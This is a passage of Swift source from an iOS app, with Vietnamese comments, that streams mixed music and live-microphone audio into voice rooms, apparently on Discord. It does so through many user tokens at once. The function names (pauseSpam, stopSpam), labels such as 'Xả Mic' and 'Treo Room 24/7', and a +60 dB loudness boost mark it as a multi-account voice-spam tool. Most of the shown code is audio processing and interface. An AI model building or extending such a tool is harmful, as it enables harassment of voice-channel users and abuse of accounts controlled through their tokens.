                self.syncMusicNowPlaying()
                self.startStreamingTask()
            }
        }
    }

    func syncMusicNowPlaying() {
        guard isPlaying else { return }
        let readyCount = activeSessions.filter { $0.isVoiceUDPReady }.count
        let countLabel = readyCount > 0 ? "\(readyCount) token" : "Đang kết nối..."
        let titleLabel = sourceMode == .liveMicOnly ? "🎙️ Nói Qua Mic • \(voicePreset.rawValue)" : currentSongTitle
        NowPlayingHelper.shared.updateSession(
            .music,
            title: titleLabel,
            detail: "\(sourceMode.rawValue) • \(countLabel) • \(earMode.rawValue)",
            isPaused: isPaused,
            elapsedTime: currentTime,
            duration: sourceMode == .liveMicOnly ? 0 : duration,
            isLiveStream: sourceMode == .liveMicOnly || duration <= 0
        )
    }

    // MARK: - TẠM DỪNG (!cam) & TIẾP TỤC (!sua)
    func pauseSpam() {
        guard isPlaying else { return }
        isPaused = true
        rtState.update { $0.isPaused = true }
        syncMicHardwareState()
        for s in activeSessions {
            s.setSpeaking(false)
        }
        localPlayer?.pause()
        statusText = "🔇 Đã tạm ngắt âm thanh & tắt Mic (Giữ Token trong phòng)"
        addLog("🔇 Đã tạm ngắt âm thanh & tắt Mic. Giữ nguyên toàn bộ Token trong phòng.")
        syncMusicNowPlaying()
    }

    func resumeSpam() {
        guard isPlaying else { return }
        isPaused = false
        rtState.update { $0.isPaused = false }
        syncMicHardwareState()
        for s in activeSessions {
            s.setSpeaking(true)
            if s.isVoiceUDPReady {
                s.primeSpeakingChannel()
            }
        }
        localPlayer?.play()
        statusText = sourceMode == .liveMicOnly ? "🎙️ Đang Nói Qua Mic trực tiếp!" : "🔊 Tiếp tục xả: \(currentSongTitle)"
        addLog("🔊 Đã mở lại âm thanh trực tiếp!")
        syncMusicNowPlaying()
    }

    // MARK: - DỪNG PHÁT & THU HỒI TOKEN
    func stop() {
        stopSpam()
    }

    func stopSpam() {
        isPlaying = false
        isPaused = false
        isMicMuted = false
        rtState.requestStop()
        realtimeThread?.cancel()
        realtimeThread = nil
        micInputLevel = 0

        let silence = Data([0xF8, 0xFF, 0xFE])
        for session in activeSessions {
            for _ in 0..<5 {
                session.sendOpusPacket(silence)
            }
            session.setSpeaking(false)
            session.stop()
        }
        activeSessions.removeAll()

        localPlayer?.stop()
        localPlayer = nil

        NowPlayingHelper.shared.endSession(.music)
        BackgroundManager.shared.stop(tag: "music")
        MultiTaskCoordinator.shared.unregisterActive(.music)

        let treoStillUsingMic = TreoRoomLiveMicManager.shared.isEnabled && !TreoRoomLiveMicManager.shared.isMuted && VoiceRoomManager.shared.isRunning
        if !treoStillUsingMic {
            LiveMicCaptureEngine.shared.stopCapture(restorePlaybackSession: false)
            BackgroundManager.shared.releaseMicrophoneAndSyncSession()
        }

        statusText = "⛩️ Đã dừng phát & tắt Mic (Chưa hoạt động)"
        currentTime = 0
        streamFrameIndex = 0
    }

    func seek(to seconds: Double) {
        guard let decoder = currentDecoder, decoder.durationSeconds > 0 else { return }
        let clampedSec = min(decoder.durationSeconds, max(0.0, seconds))
        let targetSample = clampedSec * 48000.0
        rtState.requestSeek(sampleIndex: targetSample)
        streamFrameIndex = Int(targetSample / 960.0)
        currentTime = clampedSec
        localPlayer?.currentTime = clampedSec
        if isPlaying { syncMusicNowPlaying() }
    }

    func skip(by deltaSeconds: Double) {
        guard let decoder = currentDecoder, decoder.durationSeconds > 0 else { return }
        seek(to: currentTime + deltaSeconds)
    }

    private func handleRealtimeTrackEnded(generation: UInt64) {
        guard isPlaying, generation == trackGenCounter else { return }
        if loopMode == .loopOne || playlist.count <= 1 {
            rtState.requestSeek(sampleIndex: 0)
            currentTime = 0
            streamFrameIndex = 0
            localPlayer?.currentTime = 0
        } else {
            playNext()
        }
    }

    // MARK: - REAL-TIME 20.000ms MACH PACED AUDIO ENGINE (0% MAINACTOR STALL — HẾT SẠCH GIẬT TIẾNG!)
    private func startStreamingTask() {
        rtState.requestStop()
        realtimeThread?.cancel()
        realtimeThread = nil

        let curMode = sourceMode
        let curPaused = isPaused
        let curMicMuted = isMicMuted
        let curDuck = autoDuckMusic
        let curVol = volume
        let curBoostDb = boostDb
        let curMicGainDb = micGainDb
        let curGate = micNoiseGate
        let curBass = bassAmount
        let curClarity = vocalClarity
        let curClean = isCleanMode
        let curMax = isMaxMode
        let curSpd = playbackSpeed
        let curFX = audioFX
        let curVoice = voicePreset
        let curPitch = pitchSemitones
        let curEcho = echoAmount
        let curReverb = reverbStyle
        let curEar = earMode
        let curPan = manualPan
        let curDec = currentDecoder
        let curGen = trackGenCounter
        let curSess = activeSessions
        let initialSample = currentTime * 48000.0

        guard let dspCfg = (curMode.usesMicrophone ? RemoteFeatureVault.shared.audioDspConfig(scope: .liveMic) : nil)
                ?? RemoteFeatureVault.shared.audioDspConfig(scope: .music) else {
            addLog("❌ Chưa nạp cấu hình Studio DSP từ Cloudflare (Yêu cầu xác thực lại)!")
            statusText = "❌ Thiếu cấu hình DSP từ Cloudflare"
            stopSpam()
            return
        }

        rtState.resetForStart { s in
            s.sourceMode = curMode
            s.isPaused = curPaused
            s.isMicMuted = curMicMuted
            s.autoDuckMusic = curDuck
            s.volume = curVol
            s.boostDb = curBoostDb
            s.micGainDb = curMicGainDb
            s.micNoiseGate = curGate
            s.bassAmount = curBass
            s.vocalClarity = curClarity
            s.isCleanMode = curClean
            s.isMaxMode = curMax
            s.playbackSpeed = curSpd
            s.audioFX = curFX
            s.voicePreset = curVoice
            s.pitchSemitones = curPitch
            s.echoAmount = curEcho
            s.reverbStyle = curReverb
            s.earMode = curEar
            s.manualPan = curPan
            s.decoder = curDec
            s.trackGeneration = curGen
            s.sessions = curSess
        }
        if initialSample > 0 {
            rtState.requestSeek(sampleIndex: initialSample)
        }

        let stateRef = self.rtState
        let opusSR = Int32(dspCfg.opus_sample_rate ?? 48000)
        let opusCh = Int32(dspCfg.opus_channels ?? 2)
        let opusBR = Int32(dspCfg.opus_bitrate ?? 256000)

        let thread = Thread { [weak self] in
            Thread.current.name = "QT.AudioRTP.Realtime20ms"
            Thread.current.qualityOfService = .userInteractive
            Thread.current.threadPriority = 1.0

            guard let encoder = NativeOpusEncoder(sampleRate: opusSR, channels: opusCh, bitRate: opusBR) else {
                DispatchQueue.main.async { [weak self] in
                    self?.addLog("❌ Lỗi nghiêm trọng: Không thể khởi tạo bộ mã hóa Opus 192kbps!")
                    self?.statusText = "❌ Lỗi bộ mã hóa Opus"
                }
                return
            }

            let voiceDSP = RealtimeAudioDSPProcessor(dspConfig: dspCfg)
            let musicFXDSP = RealtimeAudioDSPProcessor(dspConfig: dspCfg)
            let masterDSP = RealtimeAudioDSPProcessor(dspConfig: dspCfg)

            var musicL = [Float](repeating: 0, count: 960)
            var musicR = [Float](repeating: 0, count: 960)
            var micMono = [Float](repeating: 0, count: 960)
            var micL = [Float](repeating: 0, count: 960)
            var micR = [Float](repeating: 0, count: 960)
            var mixL = [Float](repeating: 0, count: 960)
            var mixR = [Float](repeating: 0, count: 960)
            let silenceOpus = Data([0xF8, 0xFF, 0xFE])

            var sampleCursor: Double = initialSample
            var activeGen: UInt64 = curGen
            var notifiedEndGen: UInt64 = UInt64.max
            var duckGain: Float = 1.0
            var micHoldoverFrames: Int = 0
            var tickCount: Int = 0

            let stepTicks = MachRealtimeClock.nanosToAbs(20_000_000) // Chính xác 20.000ms mỗi gói RTP
            let maxCatchupTicks = MachRealtimeClock.nanosToAbs(60_000_000)
            var nextDeadline = mach_absolute_time()

            while !Thread.current.isCancelled {
                nextDeadline &+= stepTicks
                let poll = stateRef.pollTick()
                if poll.shouldStop { break }

                let cfg = poll.config
                if tickCount % 150 == 0 {
                    if !SecurityGuard.shared.verifyExecutionPermit() {
                        DispatchQueue.main.async { [weak self] in
                            self?.stopSpam()
                        }
                        break
                    }
                    if cfg.sourceMode != .liveMicOnly && !RemoteFeatureVault.shared.hasValidPermit(for: .music) {
                        Task { _ = await LicenseManager.shared.authorizeFeature(.music) }
                    }
                    if cfg.sourceMode.usesMicrophone && !RemoteFeatureVault.shared.hasValidPermit(for: .liveMic) {
                        Task { _ = await LicenseManager.shared.authorizeFeature(.liveMic) }
                    }
                }
                if cfg.trackGeneration != activeGen {
                    activeGen = cfg.trackGeneration
                    sampleCursor = 0
                    notifiedEndGen = UInt64.max
                    masterDSP.triggerSeekMicroFade()
                }
                if let seekSample = poll.seekSample {
                    sampleCursor = seekSample
                    notifiedEndGen = UInt64.max
                    masterDSP.triggerSeekMicroFade()
                }

                if cfg.isPaused {
                    let now = mach_absolute_time()
                    if nextDeadline > now { mach_wait_until(nextDeadline) }
                    else { nextDeadline = now }
                    continue
                }

                // 1. Nhánh Giải Mã Nhạc Nội Suy Mẫu Mượt (Không bao giờ nhảy cóc khung 20ms gây giật tiếng!)
                var hasMusicAudio = false
                if cfg.sourceMode == .musicOnly || cfg.sourceMode == .musicAndMic {
                    if let dec = cfg.decoder, !dec.leftSamples.isEmpty {
                        let lArr = dec.leftSamples
                        let rArr = dec.rightSamples
                        let total = lArr.count
                        var effSpeed = Double(cfg.playbackSpeed)
                        if cfg.audioFX == .nightcore { effSpeed = 1.25 }
                        else if cfg.audioFX == .slowed { effSpeed = 0.85 }
                        effSpeed = max(0.4, min(2.2, effSpeed))

                        if Int(sampleCursor) + 2 >= total {
                            for i in 0..<960 { musicL[i] = 0; musicR[i] = 0 }
                            if notifiedEndGen != activeGen {
                                notifiedEndGen = activeGen
                                let endedGen = activeGen
                                DispatchQueue.main.async { [weak self] in
                                    self?.handleRealtimeTrackEnded(generation: endedGen)
                                }
                            }
                        } else {
                            hasMusicAudio = true
                            let maxIdx = total - 1
                            for i in 0..<960 {
                                let i0 = min(maxIdx, max(0, Int(sampleCursor)))
                                let i1 = min(maxIdx, i0 + 1)
                                let frac = Float(sampleCursor - Double(i0))
                                musicL[i] = lArr[i0] * (1.0 - frac) + lArr[i1] * frac
                                musicR[i] = rArr[i0] * (1.0 - frac) + rArr[i1] * frac
                                sampleCursor += effSpeed
                            }
                        }
                    } else {
                        for i in 0..<960 { musicL[i] = 0; musicR[i] = 0 }
                    }
                }

                // 2. Nhánh Thu Giọng Trực Tiếp Từ Mic iPhone + Studio Conditioner (90Hz HPF + Chest Bass + Ear Presence + De-Esser) + Vang Đại Sảnh
                var hasMicVoice = false
                var activelySpeaking = false
                var micPeakRaw: Float = 0
                let isCavern = (cfg.reverbStyle == .cavernRoar || cfg.voicePreset == .cavernRoar)
                let effEchoTail = max(cfg.echoAmount, isCavern ? 1.75 : (cfg.voicePreset == .echoKaraoke ? 0.95 : (cfg.voicePreset == .demon ? 0.55 : 0.0)))
                if cfg.sourceMode == .liveMicOnly || cfg.sourceMode == .musicAndMic {
                    let voiced = !cfg.isMicMuted && LiveMicCaptureEngine.shared.popFrame960(into: &micMono, noiseGateThreshold: cfg.micNoiseGate)
                    activelySpeaking = voiced
                    if voiced {
                        // Giữ mở kênh đủ lâu (tới 5.5 giây ở chế độ Vang Hút Hang Động) để đuôi vang gầm ngân trọn vẹn!
                        micHoldoverFrames = isCavern
                            ? max(80, Int(95.0 + min(2.5, effEchoTail) * 72.0))
                            : max(20, Int(22.0 + min(2.5, effEchoTail) * 58.0))
                    } else if micHoldoverFrames > 0 {
                        micHoldoverFrames -= 1
                    }
                    if voiced || micHoldoverFrames > 0 {
                        hasMicVoice = true
                        if voiced {
                            micPeakRaw = voiceDSP.applyLiveMicConditioner(
                                mono: &micMono,
                                micGainDb: cfg.micGainDb,
                                voiceBass: cfg.bassAmount,
                                leftOut: &micL,
                                rightOut: &micR
                            )
                        } else {
                            for i in 0..<960 { micL[i] = 0; micR[i] = 0 }
                        }
                        if cfg.voicePreset != .normal || abs(cfg.pitchSemitones) > 0.08 || effEchoTail > 0.01 {
                            voiceDSP.applyVoiceChanger(
                                left: &micL,
                                right: &micR,
                                preset: cfg.voicePreset,
                                pitchOffsetSemitones: cfg.pitchSemitones,
                                echoAmount: cfg.echoAmount,
                                reverbStyle: cfg.reverbStyle
                            )
                        }
                    } else {
                        for i in 0..<960 { micL[i] = 0; micR[i] = 0 }
                    }
                }

                // 3. Hòa Trộn (Mix) + Vang Đại Sảnh / Vang Hút Cho Cả Nhạc & Giọng Nói + Auto-Duck Mượt
                var shouldSendSilence = false
                switch cfg.sourceMode {
                case .musicOnly:
                    if hasMusicAudio {
                        for i in 0..<960 { mixL[i] = musicL[i]; mixR[i] = musicR[i] }
                        if cfg.voicePreset != .normal || abs(cfg.pitchSemitones) > 0.08 || effEchoTail > 0.01 {
                            musicFXDSP.applyVoiceChanger(
                                left: &mixL,
                                right: &mixR,
                                preset: cfg.voicePreset,
                                pitchOffsetSemitones: cfg.pitchSemitones,
                                echoAmount: cfg.echoAmount,
                                reverbStyle: cfg.reverbStyle
                            )
                        }
                    } else {
                        shouldSendSilence = true
                    }
                case .liveMicOnly:
                    if hasMicVoice {
                        for i in 0..<960 { mixL[i] = micL[i]; mixR[i] = micR[i] }
                    } else {
                        shouldSendSilence = true
                    }
                case .musicAndMic:
                    if !hasMusicAudio && !hasMicVoice {
                        shouldSendSilence = true
                    } else {
                        if hasMusicAudio && cfg.echoAmount > 0.03 {
                            musicFXDSP.applyVoiceChanger(
                                left: &musicL,
                                right: &musicR,
                                preset: .normal,
                                pitchOffsetSemitones: 0,
                                echoAmount: cfg.echoAmount * 0.45,
                                reverbStyle: cfg.reverbStyle
                            )
                        }
                        let targetDuck: Float = (cfg.autoDuckMusic && activelySpeaking) ? 0.34 : 1.0
                        for i in 0..<960 {
                            duckGain += 0.008 * (targetDuck - duckGain)
                            mixL[i] = (hasMusicAudio ? musicL[i] * duckGain : 0) + (hasMicVoice ? micL[i] : 0)
                            mixR[i] = (hasMusicAudio ? musicR[i] * duckGain : 0) + (hasMicVoice ? micR[i] : 0)
                        }
                    }
                }

                // 4. Nén Công Suất Cực Đại theo dB (+60 dB!) + Chỉnh Tai Trái / Phải / Giữa / 8D + Gửi Opus 256kbps
                var outPeak: Float = 0
                var outFrameDb: Float = -60.0
                if shouldSendSilence {
                    for s in cfg.sessions where s.isVoiceUDPReady {
                        s.sendOpusPacket(silenceOpus)
                    }
                } else {
                    let masterRes = masterDSP.applyMasterLoudnessAndStereoPan(
                        left: &mixL,
                        right: &mixR,
                        volume: cfg.volume,
                        boostDb: cfg.boostDb,
                        bassAmount: cfg.bassAmount,
                        vocalClarity: cfg.vocalClarity,
                        isCleanMode: cfg.isCleanMode,
                        isMaxMode: cfg.isMaxMode,
                        audioFX: cfg.audioFX,
                        earMode: cfg.earMode,
                        manualPan: cfg.manualPan
                    )
                    outPeak = masterRes.level
                    outFrameDb = masterRes.outputDbFS
                    if let opus = encoder.encode(leftChannel: mixL, rightChannel: mixR) {
                        for s in cfg.sessions where s.isVoiceUDPReady {
                            s.sendOpusPacket(opus)
                        }
                    }
                }

                // 5. Cập nhật thanh thời gian, đồng hồ dBFS & Visualizer nhẹ nhàng 8 lần/giây (KHÔNG khóa luồng âm thanh!)
                tickCount &+= 1
                if tickCount % 6 == 0 {
                    let curSec = sampleCursor / 48000.0
                    let lvlBase = max(0.08, min(0.98, CGFloat(outPeak)))
                    let mLvl = min(1.0, micPeakRaw)
                    let reportDb = outFrameDb
                    let syncNP = (tickCount % 60 == 0)
                    DispatchQueue.main.async { [weak self] in
                        guard let self = self, self.isPlaying else { return }
                        if !self.isUserScrubbing && self.sourceMode != .liveMicOnly {
                            self.currentTime = curSec
                        }
                        self.micInputLevel = mLvl
                        self.outputDbFS = reportDb
                        self.visualizerLevels = [
                            max(0.15, lvlBase * 0.72),
                            max(0.18, min(0.98, lvlBase * 0.95)),
                            max(0.15, min(0.98, lvlBase * 1.05)),
                            max(0.16, lvlBase * 0.80),
                            max(0.20, min(0.98, lvlBase * 1.08)),
                            max(0.15, lvlBase * 0.86),
                            max(0.18, min(0.98, lvlBase * 0.92)),
                            max(0.14, lvlBase * 0.68)
                        ]
                        if syncNP {
                            self.syncMusicNowPlaying()
                        }
                    }
                }

                // 6. Ngủ chính xác theo đồng hồ phần cứng Mach (sai số < 0.1ms)
                let now = mach_absolute_time()
                if nextDeadline > now {
                    mach_wait_until(nextDeadline)
                } else if now - nextDeadline > maxCatchupTicks {
                    nextDeadline = now
                }
            }
        }
        self.realtimeThread = thread
        thread.start()
    }

    nonisolated func audioPlayerDidFinishPlaying(_ player: AVAudioPlayer, successfully flag: Bool) {
        Task { @MainActor [weak self] in
            guard let self = self else { return }
            self.playNext()
        }
    }
}

// ==============================================================================
// MARK: - VOICE ROOM & XẢ MIC TAB VIEW (MODULAR STUDIO CONTROL DECK — ZERO-CRASH)
// ==============================================================================

enum VoiceRoomActiveSheet: String, Identifiable {
    case guildPicker
    case musicDocument
    case musicPhoto
    case streamMedia
    case camMedia
    case streamPhoto
    case camPhoto
    var id: String { rawValue }
}

private struct VoiceLivePulseDot: View {
    let color: Color
    var ringSize: CGFloat = 18
    var dotSize: CGFloat = 9
    var duration: Double = 0.95
    @State private var pulsing = false

    var body: some View {
        ZStack {
            Circle()
                .fill(color.opacity(0.28))
                .frame(width: ringSize, height: ringSize)
                .scaleEffect(pulsing ? 1.25 : 0.82)
            Circle()
                .fill(color)
                .frame(width: dotSize, height: dotSize)
        }
        .onAppear {
            DispatchQueue.main.async {
                withAnimation(.easeInOut(duration: duration).repeatForever(autoreverses: true)) {
                    pulsing = true
                }
            }
        }
    }
}

private enum VoiceStudioUI {
    static func safeInt(_ value: Float) -> Int {
        guard value.isFinite else { return 0 }
        return Int(min(Float(Int.max / 2), max(Float(Int.min / 2), value)))
    }

    static func safeInt(_ value: Double) -> Int {
        guard value.isFinite else { return 0 }
        return Int(min(1_000_000_000.0, max(-1_000_000_000.0, value)))
    }

    @MainActor
    static func activeTokens(in app: AppState) -> [TokenInfo] {
        let validTokens = app.tokens.filter { $0.isValid }
        if !app.selectedTokenIds.isEmpty {
            let selectedValid = validTokens.filter { app.selectedTokenIds.contains($0.id) }
            if !selectedValid.isEmpty { return selectedValid }
        }
        if let at = app.activeToken, at.isValid { return [at] }
        return validTokens
    }

    @MainActor
    static func singleTokenList(in app: AppState) -> [TokenInfo] {
        if let at = app.activeToken, at.isValid { return [at] }
        if let f = app.tokens.first(where: { $0.isValid }) { return [f] }
        return []
    }

    static func formatTime(_ d: Date) -> String {
        let df = DateFormatter()
        df.dateFormat = "HH:mm:ss"
        return df.string(from: d)
    }

    static func formatSeconds(_ sec: Double) -> String {
        let s = max(0, safeInt(sec))
        let m = s / 60
        let r = s % 60
        return String(format: "%02d:%02d", m, r)
    }

    static func shortQualityTitle(_ q: TreoVideoQualityMode) -> String {
        switch q {
        case .autoNitro: return "Tự động Nitro"
        case .hd720p30: return "720p • 30fps"
        case .fhd1080p60: return "1080p • 60fps"
        }
    }

    static func fxSymbol(for fx: SpamAudioFX) -> String {
        let lower = fx.rawValue.lowercased()
        if lower.contains("bass") { return "speaker.wave.3.fill" }
        if lower.contains("night") { return "bolt.fill" }
        if lower.contains("slow") { return "moon.stars.fill" }
        if lower.contains("ear") { return "flame.fill" }
        return "waveform"
    }

    static func logLineColor(for message: String) -> Color {
        if message.contains("❌") || message.contains("Lỗi") || message.contains("lỗi") {
            return Color(red: 1.0, green: 0.45, blue: 0.45)
        }
        if message.contains("✅") || message.contains("🎬") || message.contains("sẵn sàng") {
            return Color(red: 0.36, green: 0.92, blue: 0.56)
        }
        if message.contains("⚠️") {
            return Color(red: 1.0, green: 0.78, blue: 0.32)
        }
        if message.contains("🌙") || message.contains("⚡") || message.contains("🔐") || message.contains("🌐") || message.contains("📺") {
            return Color(red: 0.46, green: 0.84, blue: 1.0)
        }
        return Color(white: 0.84)
    }

    static func card<Content: View>(
        borderColor: Color = Color.primary.opacity(0.07),
        borderWidth: CGFloat = 1,
        @ViewBuilder content: () -> Content
    ) -> some View {
        VStack(alignment: .leading, spacing: 14) {
            content()
        }
        .padding(16)
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(Color(UIColor.secondarySystemGroupedBackground))
        .clipShape(RoundedRectangle(cornerRadius: 20, style: .continuous))
        .overlay(
            RoundedRectangle(cornerRadius: 20, style: .continuous)
                .stroke(borderColor, lineWidth: borderWidth)
        )
        .shadow(color: Color.black.opacity(0.05), radius: 10, y: 4)
    }

    static func iconSquircle(systemName: String, colors: [Color], size: CGFloat = 34) -> some View {
        ZStack {
            RoundedRectangle(cornerRadius: size * 0.30, style: .continuous)
                .fill(LinearGradient(colors: colors, startPoint: .topLeading, endPoint: .bottomTrailing))
                .frame(width: size, height: size)
            Image(systemName: systemName)
                .font(.system(size: size * 0.45, weight: .bold))
                .foregroundColor(.white)
        }
    }

    static func microBadge(_ text: String, bg: Color, fg: Color = .white) -> some View {
        Text(text)
            .font(.system(size: 9, weight: .black, design: .rounded))
            .tracking(0.3)
            .padding(.horizontal, 7)
            .padding(.vertical, 3)
            .background(bg)
            .foregroundColor(fg)
            .clipShape(Capsule())
    }

    static func tactileOptionPill(
        title: String,
        icon: String,
        isSelected: Bool,
        accent: Color,
        action: @escaping () -> Void
    ) -> some View {
        Button(action: action) {
            HStack(spacing: 6) {
                Image(systemName: icon)
                    .font(.system(size: 12, weight: .bold))
                Text(title)
                    .font(.system(size: 12, weight: .bold, design: .rounded))
                    .lineLimit(1)
                    .minimumScaleFactor(0.82)
            }
            .frame(maxWidth: .infinity)
            .padding(.vertical, 10)
            .background(isSelected ? accent.opacity(0.16) : Color(UIColor.tertiarySystemGroupedBackground))
            .foregroundColor(isSelected ? accent : .secondary)
            .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
            .overlay(
                RoundedRectangle(cornerRadius: 12, style: .continuous)
                    .stroke(isSelected ? accent.opacity(0.45) : Color.clear, lineWidth: 1.2)
            )
        }
        .buttonStyle(.plain)
    }

    static func tactileFeatureTile(
        title: String,
        subtitle: String,
        icon: String,
        isOn: Bool,
        activeColor: Color,
        action: @escaping () -> Void
    ) -> some View {
        Button(action: action) {
            VStack(alignment: .leading, spacing: 8) {
                HStack {
                    Image(systemName: icon)
                        .font(.system(size: 15, weight: .bold))
                        .foregroundColor(isOn ? .white : activeColor)
                        .frame(width: 30, height: 30)
                        .background(isOn ? activeColor : activeColor.opacity(0.14))
                        .clipShape(RoundedRectangle(cornerRadius: 9, style: .continuous))
                    Spacer()
                    Text(isOn ? "BẬT" : "TẮT")
                        .font(.system(size: 10, weight: .black, design: .rounded))
                        .foregroundColor(isOn ? activeColor : .secondary)
                }

                VStack(alignment: .leading, spacing: 2) {
                    Text(title)
                        .font(.system(size: 13, weight: .bold, design: .rounded))
                        .foregroundColor(.primary)
                        .lineLimit(1)
                    Text(subtitle)
                        .font(.system(size: 10))
                        .foregroundStyle(.secondary)
                        .lineLimit(1)
                }
            }
            .padding(12)
            .frame(maxWidth: .infinity, alignment: .leading)
            .background(isOn ? activeColor.opacity(0.11) : Color(UIColor.tertiarySystemGroupedBackground))
            .clipShape(RoundedRectangle(cornerRadius: 14, style: .continuous))
            .overlay(
                RoundedRectangle(cornerRadius: 14, style: .continuous)
                    .stroke(isOn ? activeColor.opacity(0.45) : Color.clear, lineWidth: 1.2)
            )
        }
        .buttonStyle(.plain)
    }

    static func presetChip(label: String, isSelected: Bool, color: Color, action: @escaping () -> Void) -> some View {
        Button(action: action) {
            Text(label)
                .font(.system(size: 11, weight: .bold, design: .rounded))
                .frame(maxWidth: .infinity)
                .padding(.vertical, 6)
                .background(isSelected ? color : Color(UIColor.secondarySystemGroupedBackground))
                .foregroundColor(isSelected ? .white : .primary)
                .clipShape(Capsule())
        }
        .buttonStyle(.plain)
    }

    @ViewBuilder
    static func cacheReadinessView(status: H264CacheStatus, accent: Color) -> some View {
        switch status {
        case .none:
            EmptyView()
        case .directPassthrough:
            HStack(spacing: 5) {
                Image(systemName: "checkmark.seal.fill").font(.system(size: 11))
                Text("Sẵn sàng chạy nền Full Video (Direct 0% GPU)")
                    .font(.system(size: 10, weight: .bold))
                    .lineLimit(1)
            }
            .foregroundColor(.green)
            .padding(.horizontal, 8)
            .padding(.vertical, 4)
            .background(Color.green.opacity(0.12))
            .clipShape(Capsule())
        case .ready(let totalSec):
            HStack(spacing: 5) {
                Image(systemName: "checkmark.seal.fill").font(.system(size: 11))
                Text("Sẵn sàng chạy nền Full Video (\(formatSeconds(totalSec)) • 0% GPU)")
                    .font(.system(size: 10, weight: .bold))
                    .lineLimit(1)
            }
            .foregroundColor(.green)
            .padding(.horizontal, 8)
            .padding(.vertical, 4)
            .background(Color.green.opacity(0.12))
            .clipShape(Capsule())
        case .preparing(let pct, let cachedSec):
            let clampedPct = pct.isFinite ? min(1.0, max(0.0, pct)) : 0.0
            VStack(alignment: .leading, spacing: 4) {
                HStack(spacing: 5) {
                    ProgressView()
                        .scaleEffect(0.65)
                        .frame(width: 12, height: 12)
                    Text("Đang tối ưu chạy nền Full Video: \(safeInt(clampedPct * 100))% (\(formatSeconds(cachedSec)))")
                        .font(.system(size: 10, weight: .bold))
                        .foregroundColor(accent)
                        .lineLimit(1)
                }
                ProgressView(value: clampedPct)
                    .tint(accent)
            }
            .padding(.horizontal, 8)
            .padding(.vertical, 6)
            .background(accent.opacity(0.09))
            .clipShape(RoundedRectangle(cornerRadius: 8, style: .continuous))
        case .pausedForBackground(let pct, let cachedSec):
            let clampedPct = pct.isFinite ? min(1.0, max(0.0, pct)) : 0.0
            HStack(spacing: 5) {
                Image(systemName: "moon.stars.fill").font(.system(size: 11))
                Text("Đã tối ưu \(safeInt(clampedPct * 100))% (\(formatSeconds(cachedSec))) • Mở app để tối ưu nốt")
                    .font(.system(size: 10, weight: .bold))
                    .lineLimit(1)
            }
            .foregroundColor(.orange)
            .padding(.horizontal, 8)
            .padding(.vertical, 4)
            .background(Color.orange.opacity(0.14))
            .clipShape(Capsule())
        case .failed(let msg):
            HStack(spacing: 5) {
                Image(systemName: "exclamationmark.triangle.fill").font(.system(size: 11))
                Text(msg)
                    .font(.system(size: 10, weight: .bold))
                    .lineLimit(1)
            }
            .foregroundColor(.red)
            .padding(.horizontal, 8)
            .padding(.vertical, 4)
            .background(Color.red.opacity(0.12))
            .clipShape(Capsule())
        }
    }
}

private struct VoiceTerminalLogCard: View {
    let title: String
    let accent: Color
    let logs: [VoiceLogEntry]
    let onClear: () -> Void
    @State private var copied = false

    var body: some View {
        VoiceStudioUI.card {
            HStack(spacing: 10) {
                VoiceStudioUI.iconSquircle(systemName: "terminal.fill", colors: [accent, accent.opacity(0.7)], size: 30)
                VStack(alignment: .leading, spacing: 1) {
                    Text(title)
                        .font(.system(size: 15, weight: .bold, design: .rounded))
                    Text("\(logs.count) dòng gần nhất")
                        .font(.caption2)
                        .foregroundStyle(.secondary)
                }
                Spacer()

                Button {
                    let dump = logs.map { "[\(VoiceStudioUI.formatTime($0.timestamp))] \($0.message)" }.joined(separator: "\n")
                    UIPasteboard.general.string = dump
                    copied = true
                    DispatchQueue.main.asyncAfter(deadline: .now() + 1.5) {
                        copied = false
                    }
                } label: {
                    HStack(spacing: 4) {
                        Image(systemName: copied ? "checkmark" : "doc.on.doc")
                        Text(copied ? "Đã copy" : "Copy")
                    }
                    .font(.caption2.bold())
                    .padding(.horizontal, 9)
                    .padding(.vertical, 5)
                    .background(copied ? Color.green.opacity(0.16) : Color(UIColor.tertiarySystemGroupedBackground))
                    .foregroundColor(copied ? .green : .primary)
                    .clipShape(Capsule())
                }

                Button(action: onClear) {
                    Image(systemName: "trash")
                        .font(.caption.bold())
                        .padding(6)
                        .background(Color.red.opacity(0.12))
                        .foregroundColor(.red)
                        .clipShape(Circle())
                }
            }

            ScrollView {
                LazyVStack(alignment: .leading, spacing: 5) {
                    ForEach(logs) { log in
                        HStack(alignment: .top, spacing: 6) {
                            Text(VoiceStudioUI.formatTime(log.timestamp))
                                .font(.system(size: 10, weight: .semibold, design: .monospaced))
                                .foregroundColor(Color(white: 0.52))
                            Text(log.message)
                                .font(.system(size: 11, design: .monospaced))
                                .foregroundColor(VoiceStudioUI.logLineColor(for: log.message))
                                .fixedSize(horizontal: false, vertical: true)
                        }
                    }
                }
                .padding(10)
            }
            .frame(height: 145)
            .background(Color(red: 0.08, green: 0.09, blue: 0.13))
            .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
            .overlay(
                RoundedRectangle(cornerRadius: 12, style: .continuous)
                    .stroke(Color.white.opacity(0.08), lineWidth: 1)
            )
        }
    }
}

struct VoiceRoomTabView: View {
    @EnvironmentObject var app: AppState
    @EnvironmentObject var voiceRoom: VoiceRoomManager
    @EnvironmentObject var musicStream: MusicStreamManager
    @ObservedObject private var license = LicenseManager.shared

    @State private var mode: TabMode = .xaMic
    enum TabMode: String, CaseIterable, Identifiable {
        case xaMic = "Xả Mic & Nhạc"
        case treoRoom = "Treo Room 24/7"
        var id: String { rawValue }
    }

    @State private var activeSheet: VoiceRoomActiveSheet? = nil

    private var accentStart: Color {
        mode == .xaMic ? Color(red: 0.95, green: 0.24, blue: 0.28) : Color(red: 0.36, green: 0.34, blue: 0.96)
    }

    private var accentEnd: Color {
        mode == .xaMic ? Color(red: 1.0, green: 0.50, blue: 0.14) : Color(red: 0.62, green: 0.28, blue: 0.95)
    }

    private var accentGradient: LinearGradient {
        LinearGradient(colors: [accentStart, accentEnd], startPoint: .topLeading, endPoint: .bottomTrailing)
    }

    private var isAnyBackgroundEngineActive: Bool {
        voiceRoom.isRunning || musicStream.isPlaying
    }

    var body: some View {
        VStack(spacing: 0) {
            studioTopBar
            floatingModeSwitcher
                .padding(.horizontal, 16)
                .padding(.top, 6)
                .padding(.bottom, 10)

            ScrollView(showsIndicators: false) {
                LazyVStack(spacing: 16) {
                    if mode == .xaMic {
                        if !license.isFeatureUnlocked(.music) && !license.isFeatureUnlocked(.liveMic) {
